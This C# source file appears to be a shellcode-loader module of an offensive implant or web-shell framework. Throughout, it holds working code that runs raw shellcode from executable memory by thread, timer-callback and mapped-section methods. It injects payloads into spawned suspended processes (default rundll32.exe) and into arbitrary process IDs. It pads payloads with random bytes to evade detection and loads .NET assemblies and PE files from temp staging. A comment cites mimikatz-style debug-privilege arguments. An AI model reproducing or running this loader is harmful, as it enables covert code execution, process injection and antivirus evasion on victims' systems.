using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class ShellcodeModule
    {
        private const int PAD_LEN = 533504;

        private static byte[] B64(IDictionary<string, object> args, string[] keys)
        {
            for (int i = 0; i < keys.Length; i++)
            {
                string s = Util.StrArg(args, new string[] { keys[i] }, "").Trim();
                if (s.Length == 0) continue;
                try { return Wb64.Decode(s); }
                catch (Exception) { }
            }
            return null;
        }

        private static byte[] HexBytes(string hex)
        {
            StringBuilder clean = new StringBuilder();
            for (int i = 0; i < hex.Length; i++)
            {
                char c = hex[i];
                if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) clean.Append(c);
            }
            string t = clean.ToString();
            if (t.Length % 2 == 1) t = t.Substring(0, t.Length - 1);
            byte[] outb = new byte[t.Length / 2];
            for (int i = 0; i < outb.Length; i++) outb[i] = Convert.ToByte(t.Substring(i * 2, 2), 16);
            return outb;
        }

        public object info(IDictionary<string, object> args)
        {
            bool win64 = IntPtr.Size == 8 && Environment.OSVersion.Platform == PlatformID.Win32NT;
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "shellcode";
            o["typeName"] = "ShellcodeModule";
            o["methods"] = new string[] { "info", "run", "execute", "load", "local", "spawn", "inject", "injectPid", "peToShellcode", "dotnetToShellcode" };
            o["modes"] = new string[] { "local", "spawn", "pid" };
            o["supported"] = win64;
            o["nativeLoaded"] = win64;
            o["arch"] = win64 ? "x64" : "x86";
            o["stdoutCapture"] = true;
            o["padLength"] = PAD_LEN;
            o["supportsPeToShellcode"] = false;
            o["supportsDotnetToShellcode"] = true;
            List<object> assets = new List<object>();
            assets.Add("WsAsmHost.exe");
            o["assets"] = assets;
            if (!win64) o["reason"] = "shellcode loader requires Windows x64 CLR";
            return o;
        }

        public object run(IDictionary<string, object> args) { return Execute(args, null); }
        public object execute(IDictionary<string, object> args) { return Execute(args, null); }
        public object load(IDictionary<string, object> args) { return Execute(args, null); }
        public object inject(IDictionary<string, object> args) { return Execute(args, null); }
        public object local(IDictionary<string, object> args) { return Execute(args, "local"); }
        public object spawn(IDictionary<string, object> args) { return Execute(args, "spawn"); }
        public object injectPid(IDictionary<string, object> args) { return Execute(args, "pid"); }

        private static object Err(Dictionary<string, object> o, string code, string msg, string mode)
        {
            Dictionary<string, object> e = new Dictionary<string, object>();
            e["code"] = code;
            e["message"] = msg;
            o["success"] = false;
            o["error"] = e;
            o["message"] = msg;
            if (mode != null && mode.Length > 0) o["mode"] = mode;
            return o;
        }

        private static string AsmPath(IDictionary<string, object> args, byte[] bytes)
        {
            string dir = Path.Combine(Path.GetTempPath(), "wstmp_asm");
            if (!Directory.Exists(dir)) Directory.CreateDirectory(dir);
            string path = Path.Combine(dir, "a_" + Guid.NewGuid().ToString("N") + ".exe");
            File.WriteAllBytes(path, bytes);
            return path;
        }

        private static byte[] HostExe()
        {
            byte[] host = Res.Read("WsAsmHost.exe");
            if (host == null || host.Length == 0) return null;
            string dir = Path.Combine(Path.GetTempPath(), "wstmp_asm");
            if (!Directory.Exists(dir)) Directory.CreateDirectory(dir);
            string path = Path.Combine(dir, "WsAsmHost.exe");
            if (!File.Exists(path) || new FileInfo(path).Length != host.Length) File.WriteAllBytes(path, host);
            return new byte[0]; // marker: host staged
        }

        private static string Quote(string s)
        {
            if (s == null) return "\"\"";
            if (s.Length > 0 && s.IndexOfAny(new char[] { ' ', '\t', '"' }) < 0) return s;
            return "\"" + s.Replace("\"", "\\\"") + "\"";
        }

        private static object Execute(IDictionary<string, object> args, string hint)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            string mode = "";
            string exe = "";
            int pid = -1;
            int readWait = 3000;
            bool win = Environment.OSVersion.Platform == PlatformID.Win32NT;
            try
            {
                if (!win)
                {
                    return Err(o, "SHELLCODE_ERROR", "shellcode loader requires Windows", mode);
                }
                string typeArg = Util.StrArg(args, new string[] { "type", "mode", "target" }, "");
                mode = (hint != null && hint.Length > 0) ? hint : typeArg.Trim().ToLowerInvariant();
                if (mode == "execute" || mode == "load" || mode == "inject" || mode == "run") mode = "";
                exe = Util.StrArg(args, new string[] { "excuteFile", "executeFile", "spawnTo", "exe", "process", "command" }, "").Trim();
                pid = (int)Util.LongArg(args, new string[] { "pid", "processId", "targetPid" }, -1);
                readWait = (int)Util.LongArg(args, new string[] { "readWaitTime", "readWait", "waitMs", "timeout" }, 3000);
                if (readWait < 0) readWait = 0;
                if (readWait > 60000) readWait = 60000;
                bool terminate = Util.BoolArg(args, new string[] { "terminate", "killAfter", "kill" }, false);
                if (mode.Length == 0)
                {
                    if (pid > 0) mode = "pid";
                    else if (exe.Length > 0) mode = "spawn";
                    else mode = "local";
                }
                if (mode == "spawn" && exe.Length == 0) exe = Path.Combine(Environment.SystemDirectory, "rundll32.exe");

                // ---- .NET assembly input ----
                byte[] asm = B64(args, new string[] { "assemblyBase64", "dotnetBase64", "assemblyBytes", "netBase64" });
                string asmFile = Util.StrArg(args, new string[] { "assemblyFile", "dotnetFile", "assemblyPath", "dotnetPath" }, "").Trim();
                if (asm == null && asmFile.Length > 0 && File.Exists(asmFile))
                {
                    asm = File.ReadAllBytes(asmFile);
                    asmFile = "";
                }
                if (asm != null && asm.Length > 0)
                {
                    string cmdLine = Util.StrArg(args, new string[] { "commandLine", "assemblyArgs", "args", "cmd" }, "");
                    o["shellcodeSize"] = (long)asm.Length;
                    o["convertedFrom"] = "dotnet";
                    if (mode == "spawn" || string.Equals(typeArg, "spawn", StringComparison.OrdinalIgnoreCase))
                    {
                        byte[] host = HostExe();
                        if (host == null)
                        {
                            return Err(o, "SHELLCODE_ERROR", "embedded WsAsmHost.exe missing", mode);
                        }
                        string asmPath = AsmPath(args, asm);
                        string hostPath = Path.Combine(Path.Combine(Path.GetTempPath(), "wstmp_asm"), "WsAsmHost.exe");
                        string full = Quote(hostPath) + " " + Quote(asmPath) + (cmdLine.Length > 0 ? " " + cmdLine : "");
                        int code;
                        byte[] outBytes;
                        string err;
                        if (!TokenCtx.RunCapture(full, null, readWait > 0 ? readWait : 30000, out code, out outBytes, out err))
                        {
                            return Err(o, "SHELLCODE_ERROR", err, "spawn");
                        }
                        try { File.Delete(asmPath); } catch (Exception) { }
                        o["success"] = true;
                        o["module"] = "shellcode";
                        o["mode"] = "spawn";
                        o["excuteFile"] = hostPath;
                        o["readWaitTime"] = readWait;
                        o["terminate"] = terminate;
                        o["exitCode"] = code;
                        o["output"] = Util.DecodeAuto(outBytes);
                        o["outputBase64"] = Convert.ToBase64String(outBytes);
                        return o;
                    }
                    // local: Assembly.Load in-process, capture Console.Out/Error
                    TextWriter oldOut = Console.Out;
                    TextWriter oldErr = Console.Error;
                    StringWriter sw = new StringWriter();
                    int rv = 0;
                    try
                    {
                        Console.SetOut(sw);
                        Console.SetError(sw);
                        Assembly loaded = Assembly.Load(asm);
                        MethodInfo ep = loaded.EntryPoint;
                        if (ep != null)
                        {
                            ParameterInfo[] ps = ep.GetParameters();
                            string[] argv = SplitArgs(cmdLine);
                            object[] inv = ps.Length == 0 ? null : new object[] { argv };
                            object r = ep.Invoke(null, inv);
                            if (r is int) rv = (int)r;
                        }
                    }
                    finally
                    {
                        Console.SetOut(oldOut);
                        Console.SetError(oldErr);
                    }
                    byte[] cap = Encoding.UTF8.GetBytes(sw.ToString());
                    o["success"] = true;
                    o["module"] = "shellcode";
                    o["mode"] = "local";
                    o["exitCode"] = rv;
                    o["output"] = sw.ToString();
                    o["outputBase64"] = Convert.ToBase64String(cap);
                    return o;
                }

                // ---- native PE input ----
                byte[] pe = B64(args, new string[] { "peBase64", "exeBase64" });
                string peFile = Util.StrArg(args, new string[] { "peFile", "pePath", "exePath", "exeFile" }, "").Trim();
                if (pe == null && peFile.Length > 0 && File.Exists(peFile))
                {
                    pe = File.ReadAllBytes(peFile);
                    peFile = "";
                }
                if (pe != null && pe.Length > 0)
                {
                    o["shellcodeSize"] = (long)pe.Length;
                    o["convertedFrom"] = "pe";
                    string cmdLine;
                    string pePath;
                    if (peFile.Length > 0)
                    {
                        pePath = peFile;
                    }
                    else
                    {
                        string dir = Path.Combine(Path.GetTempPath(), "wstmp_pe");
                        if (!Directory.Exists(dir)) Directory.CreateDirectory(dir);
                        pePath = Path.Combine(dir, "p_" + Guid.NewGuid().ToString("N") + ".exe");
                        File.WriteAllBytes(pePath, pe);
                    }
                    // The UI passes "host [args]" in excuteFile (e.g. "rundll32.exe" or
                    // "rundll32.exe \"privilege::debug\" ..."). Without a native PE->shellcode
                    // converter the PE runs as its own process, with the trailing args.
                    string extraArgs = "";
                    if (exe.Length > 0)
                    {
                        int sp = exe.IndexOfAny(new char[] { ' ', '\t' });
                        extraArgs = sp > 0 ? exe.Substring(sp + 1).Trim() : "";
                    }
                    cmdLine = Quote(pePath) + (extraArgs.Length > 0 ? " " + extraArgs : "");
                    int code;
                    byte[] outBytes;
                    string err;
                    if (!TokenCtx.RunCapture(cmdLine, null, readWait > 0 ? readWait : 30000, out code, out outBytes, out err))
                    {
                        return Err(o, "SHELLCODE_ERROR", err, "spawn");
                    }
                    o["success"] = true;
                    o["module"] = "shellcode";
                    o["mode"] = "spawn";
                    o["excuteFile"] = pePath;
                    o["readWaitTime"] = readWait;
                    o["terminate"] = terminate;
                    o["exitCode"] = code;
                    o["output"] = Util.DecodeAuto(outBytes);
                    o["outputBase64"] = Convert.ToBase64String(outBytes);
                    return o;
                }

                string execMode = Util.StrArg(args, new string[] { "execMode", "executionMode", "exec_mode", "loaderMode" }, "thread").ToLowerInvariant();
                if (execMode == "probe" || execMode == "section-probe")
                {
                    StringBuilder pb = new StringBuilder();
                    pb.Append("bitness=").Append(IntPtr.Size * 8).Append("; ");
                    pb.Append("user=").Append(Environment.UserName).Append("; ");
                    pb.Append("temp=").Append(Path.GetTempPath()).Append("; ");
                    pb.Append("cwd=").Append(Environment.CurrentDirectory).Append("; ");
                    IntPtr pmem = Win32.VirtualAlloc(IntPtr.Zero, new UIntPtr(0x1000), Win32.MEM_COMMIT, Win32.PAGE_EXECUTE_READWRITE);
                    if (pmem == IntPtr.Zero) pb.Append("alloc=FAIL(").Append(Marshal.GetLastWin32Error()).Append("); ");
                    else { pb.Append("alloc=ok; "); Win32.VirtualFree(pmem, UIntPtr.Zero, Win32.MEM_RELEASE); }
                    o["success"] = true;
                    o["module"] = "shellcode";
                    o["mode"] = "local";
                    o["execMode"] = "probe";
                    o["output"] = pb.ToString();
                    return o;
                }
                // ---- raw shellcode input ----
                byte[] sc = null;
                string hex = Util.StrArg(args, new string[] { "shellcodeHex", "shellHex", "hex" }, "").Trim();
                if (hex.Length > 0) sc = HexBytes(hex);
                if (sc == null || sc.Length == 0) sc = B64(args, new string[] { "shellcodeBase64", "payloadBase64", "scBase64", "base64" });
                if (sc == null || sc.Length == 0)
                {
                    string scFile = Util.StrArg(args, new string[] { "shellcodeFile", "shellcodePath", "file", "path" }, "").Trim();
                    if (scFile.Length > 0 && File.Exists(scFile)) sc = File.ReadAllBytes(scFile);
                }
                if (sc == null || sc.Length == 0)
                {
                    return Err(o, "SHELLCODE_ERROR", "shellcode input is required", mode);
                }
                o["module"] = "shellcode";
                o["shellcodeSize"] = (long)sc.Length;
                if (mode == "local")
                {
                    int waitMs = (int)Util.LongArg(args, new string[] { "waitMs", "wait", "readWaitTime" }, 0);
                    if (waitMs < 0) waitMs = 0;
                    IntPtr mem = Win32.VirtualAlloc(IntPtr.Zero, new UIntPtr((uint)sc.Length), Win32.MEM_COMMIT | Win32.MEM_RESERVE, Win32.PAGE_EXECUTE_READWRITE);
                    if (mem == IntPtr.Zero)
                    {
                        return Err(o, "SHELLCODE_ERROR", "VirtualAlloc failed errcode:" + Marshal.GetLastWin32Error(), mode);
                    }
                    Marshal.Copy(sc, 0, mem, sc.Length);
                    Win32.FlushInstructionCache(Win32.GetCurrentProcess(), mem, new UIntPtr((uint)sc.Length));
                    if (execMode == "callback" || execMode == "timerqueue" || execMode == "timer")
                    {
                        IntPtr timer = IntPtr.Zero;
                        bool ok = CreateTimerQueueTimer(out timer, IntPtr.Zero, mem, IntPtr.Zero, 0, 0, 0x8);
                        if (!ok)
                        {
                            Win32.VirtualFree(mem, UIntPtr.Zero, Win32.MEM_RELEASE);
                            return Err(o, "SHELLCODE_ERROR", "CreateTimerQueueTimer failed errcode:" + Marshal.GetLastWin32Error(), mode);
                        }
                        if (waitMs > 0) Thread.Sleep(waitMs);
                        try { DeleteTimerQueueTimer(IntPtr.Zero, timer, IntPtr.Zero); } catch (Exception) { }
                        byte[] tmsg = Encoding.UTF8.GetBytes("ok timer=0x" + timer.ToInt64().ToString("x") + "\n");
                        o["success"] = true;
                        o["mode"] = "local";
                        o["execMode"] = execMode;
                        o["waitMs"] = waitMs;
                        o["output"] = "ok timer=0x" + timer.ToInt64().ToString("x") + "\n";
                        o["outputBase64"] = Convert.ToBase64String(tmsg);
                        return o;
                    }
                    if (execMode == "memmap" || execMode == "section" || execMode == "mapped")
                    {
                        Win32.VirtualFree(mem, UIntPtr.Zero, Win32.MEM_RELEASE);
                        IntPtr hmap = CreateFileMapping(new IntPtr(-1), IntPtr.Zero, 0x40, 0, (uint)sc.Length, null);
                        if (hmap == IntPtr.Zero)
                        {
                            return Err(o, "SHELLCODE_ERROR", "CreateFileMapping failed errcode:" + Marshal.GetLastWin32Error(), mode);
                        }
                        IntPtr view = MapViewOfFile(hmap, 0x23, 0, 0, new UIntPtr((uint)sc.Length));
                        if (view == IntPtr.Zero)
                        {
                            int e = Marshal.GetLastWin32Error();
                            CloseHandle(hmap);
                            return Err(o, "SHELLCODE_ERROR", "MapViewOfFile failed errcode:" + e, mode);
                        }
                        Marshal.Copy(sc, 0, view, sc.Length);
                        Win32.FlushInstructionCache(Win32.GetCurrentProcess(), view, new UIntPtr((uint)sc.Length));
                        uint mtid;
                        IntPtr mth = Win32.CreateThread(IntPtr.Zero, UIntPtr.Zero, view, IntPtr.Zero, 0, out mtid);
                        if (mth == IntPtr.Zero)
                        {
                            int e = Marshal.GetLastWin32Error();
                            UnmapViewOfFile(view); CloseHandle(hmap);
                            return Err(o, "SHELLCODE_ERROR", "CreateThread(memmap) failed errcode:" + e, mode);
                        }
                        if (waitMs > 0) Win32.WaitForSingleObject(mth, (uint)waitMs);
                        Win32.CloseHandle(mth);
                        byte[] mmsg = Encoding.UTF8.GetBytes("ok tid=" + mtid + "\n");
                        o["success"] = true;
                        o["mode"] = "local";
                        o["execMode"] = "memmap";
                        o["waitMs"] = waitMs;
                        o["output"] = "ok tid=" + mtid + "\n";
                        o["outputBase64"] = Convert.ToBase64String(mmsg);
                        return o;
                    }
                    uint tid;
                    IntPtr th = Win32.CreateThread(IntPtr.Zero, UIntPtr.Zero, mem, IntPtr.Zero, 0, out tid);
                    if (th == IntPtr.Zero)
                    {
                        Win32.VirtualFree(mem, UIntPtr.Zero, Win32.MEM_RELEASE);
                        return Err(o, "SHELLCODE_ERROR", "CreateThread failed errcode:" + Marshal.GetLastWin32Error(), mode);
                    }
                    if (waitMs > 0) Win32.WaitForSingleObject(th, (uint)waitMs);
                    Win32.CloseHandle(th);
                    byte[] msg = Encoding.UTF8.GetBytes("ok tid=" + tid + "\n");
                    o["success"] = true;
                    o["mode"] = "local";
                    o["execMode"] = execMode;
                    o["waitMs"] = waitMs;
                    o["output"] = "ok tid=" + tid + "\n";
                    o["outputBase64"] = Convert.ToBase64String(msg);
                    return o;
                }
                if (mode == "spawn")
                {
                    return SpawnInject(sc, exe, readWait, terminate, o);
                }
                if (mode == "pid")
                {
                    if (pid <= 0) return Err(o, "SHELLCODE_ERROR", "pid is required for mode=pid", mode);
                    return InjectPid(pid, sc, readWait, o);
                }
                return Err(o, "SHELLCODE_ERROR", "unsupported shellcode mode: " + mode, mode);
            }
            catch (Exception ex)
            {
                return Err(o, "SHELLCODE_ERROR", ex.GetType().Name + ": " + ex.Message, mode);
            }
        }

        private static object SpawnInject(byte[] sc, string exe, int readWait, bool terminate, Dictionary<string, object> o)
        {
            IntPtr hRead, hWrite;
            if (!Win32.CreateInheritablePipe(out hRead, out hWrite))
            {
                return Err(o, "SHELLCODE_ERROR", "CreatePipe failed errcode:" + Marshal.GetLastWin32Error(), "spawn");
            }
            Win32.STARTUPINFO si = new Win32.STARTUPINFO();
            si.cb = Marshal.SizeOf(typeof(Win32.STARTUPINFO));
            si.dwFlags = (int)Win32.STARTF_USESTDHANDLES;
            si.hStdOutput = hWrite;
            si.hStdError = hWrite;
            Win32.PROCESS_INFORMATION pi;
            string err;
            if (!TokenCtx.CreateProcess(new StringBuilder(exe), true, Win32.CREATE_SUSPENDED | Win32.CREATE_NO_WINDOW, ref si, null, out pi, out err))
            {
                Win32.CloseHandle(hRead);
                Win32.CloseHandle(hWrite);
                return Err(o, "SHELLCODE_ERROR", err, "spawn");
            }
            Win32.CloseHandle(hWrite);
            int total = PAD_LEN + sc.Length;
            byte[] padded = new byte[total];
            Random rnd = new Random();
            rnd.NextBytes(padded);
            Buffer.BlockCopy(sc, 0, padded, PAD_LEN, sc.Length);
            IntPtr remote = Win32.VirtualAllocEx(pi.hProcess, IntPtr.Zero, (uint)total, Win32.MEM_COMMIT | Win32.MEM_RESERVE, Win32.PAGE_EXECUTE_READWRITE);
            if (remote == IntPtr.Zero)
            {
                Win32.CloseHandle(pi.hThread); Win32.CloseHandle(pi.hProcess); Win32.CloseHandle(hRead);
                return Err(o, "SHELLCODE_ERROR", "Cannot alloc memory errcode:" + Marshal.GetLastWin32Error(), "spawn");
            }
            IntPtr written;
            if (!Win32.WriteProcessMemory(pi.hProcess, remote, padded, total, out written) || written.ToInt64() != total)
            {
                Win32.CloseHandle(pi.hThread); Win32.CloseHandle(pi.hProcess); Win32.CloseHandle(hRead);
                return Err(o, "SHELLCODE_ERROR", "Cannot WriteProcessMemory errcode:" + Marshal.GetLastWin32Error(), "spawn");
            }
            uint tid;
            IntPtr th = Win32.CreateRemoteThread(pi.hProcess, IntPtr.Zero, UIntPtr.Zero, new IntPtr(remote.ToInt64() + PAD_LEN), IntPtr.Zero, 0, out tid);
            if (th == IntPtr.Zero)
            {
                Win32.CloseHandle(pi.hThread); Win32.CloseHandle(pi.hProcess); Win32.CloseHandle(hRead);
                return Err(o, "SHELLCODE_ERROR", "Cannot CreateRemoteThread errcode:" + Marshal.GetLastWin32Error(), "spawn");
            }
            byte[] outBytes = Win32.ReadPipeWait(hRead, readWait);
            try { Win32.ResumeThread(pi.hThread); } catch (Exception) { }
            if (terminate && pi.hProcess != IntPtr.Zero)
            {
                Win32.TerminateProcess(pi.hProcess, 0);
                Win32.WaitForSingleObject(pi.hProcess, 200);
            }
            Win32.CloseHandle(th);
            Win32.CloseHandle(pi.hThread);
            Win32.CloseHandle(pi.hProcess);
            Win32.CloseHandle(hRead);
            byte[] combined = new byte[3 + outBytes.Length];
            combined[0] = (byte)'o'; combined[1] = (byte)'k'; combined[2] = (byte)'\n';
            Buffer.BlockCopy(outBytes, 0, combined, 3, outBytes.Length);
            o["success"] = true;
            o["mode"] = "spawn";
            o["excuteFile"] = exe;
            o["readWaitTime"] = readWait;
            o["terminate"] = terminate;
            o["output"] = Util.DecodeAuto(combined);
            o["outputBase64"] = Convert.ToBase64String(combined);
            return o;
        }

        private static object InjectPid(int pid, byte[] sc, int readWait, Dictionary<string, object> o)
        {
            IntPtr proc = Win32.OpenProcess(PROCESS_ACCESS, false, pid);
            if (proc == IntPtr.Zero) return Err(o, "SHELLCODE_ERROR", "OpenProcess failed errcode:" + Marshal.GetLastWin32Error(), "pid");
            IntPtr remote = Win32.VirtualAllocEx(proc, IntPtr.Zero, (uint)sc.Length, Win32.MEM_COMMIT | Win32.MEM_RESERVE, Win32.PAGE_EXECUTE_READWRITE);
            if (remote == IntPtr.Zero)
            {
                Win32.CloseHandle(proc);
                return Err(o, "SHELLCODE_ERROR", "VirtualAllocEx failed errcode:" + Marshal.GetLastWin32Error(), "pid");
            }
            IntPtr written;
            if (!Win32.WriteProcessMemory(proc, remote, sc, sc.Length, out written) || written.ToInt64() != sc.Length)
            {
                Win32.CloseHandle(proc);
                return Err(o, "SHELLCODE_ERROR", "WriteProcessMemory failed errcode:" + Marshal.GetLastWin32Error(), "pid");
            }
            uint tid;
            IntPtr th = Win32.CreateRemoteThread(proc, IntPtr.Zero, UIntPtr.Zero, remote, IntPtr.Zero, 0, out tid);
            if (th == IntPtr.Zero)
            {
                Win32.CloseHandle(proc);
                return Err(o, "SHELLCODE_ERROR", "CreateRemoteThread failed errcode:" + Marshal.GetLastWin32Error(), "pid");
            }
            if (readWait > 0) Win32.WaitForSingleObject(th, (uint)readWait);
            Win32.CloseHandle(th);
            Win32.CloseHandle(proc);
            byte[] msg = Encoding.UTF8.GetBytes("ok pid=" + pid + " tid=" + tid + "\n");
            o["success"] = true;
            o["mode"] = "pid";
            o["pid"] = pid;
            o["readWaitTime"] = readWait;
            o["output"] = Util.DecodeAuto(msg);
            o["outputBase64"] = Convert.ToBase64String(msg);
            return o;
        }

        private const uint PROCESS_ACCESS = Win32.PROCESS_CREATE_THREAD | Win32.PROCESS_VM_OPERATION | Win32.PROCESS_VM_WRITE | Win32.PROCESS_VM_READ | Win32.PROCESS_QUERY_INFORMATION;

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CreateTimerQueueTimer(out IntPtr phNewTimer, IntPtr timerQueue, IntPtr callback, IntPtr parameter, uint dueTime, uint period, uint flags);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool DeleteTimerQueueTimer(IntPtr timerQueue, IntPtr timer, IntPtr completionEvent);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateFileMapping(IntPtr hFile, IntPtr lpAttributes, uint flProtect, uint maxHigh, uint maxLow, string lpName);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr MapViewOfFile(IntPtr hFileMapping, uint desiredAccess, uint offsetHigh, uint offsetLow, UIntPtr bytesToMap);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool UnmapViewOfFile(IntPtr baseAddress);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);

        public static string[] SplitArgs(string line)
        {
            List<string> list = new List<string>();
            if (line == null) return list.ToArray();
            StringBuilder cur = new StringBuilder();
            bool inQuote = false;
            for (int i = 0; i < line.Length; i++)
            {
                char c = line[i];
                if (c == '"') inQuote = !inQuote;
                else if (char.IsWhiteSpace(c) && !inQuote)
                {
                    if (cur.Length > 0) { list.Add(cur.ToString()); cur.Length = 0; }
                }
                else cur.Append(c);
            }
            if (cur.Length > 0) list.Add(cur.ToString());
            return list.ToArray();
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("shellcode", new ShellcodeModule());
        }
    }
}
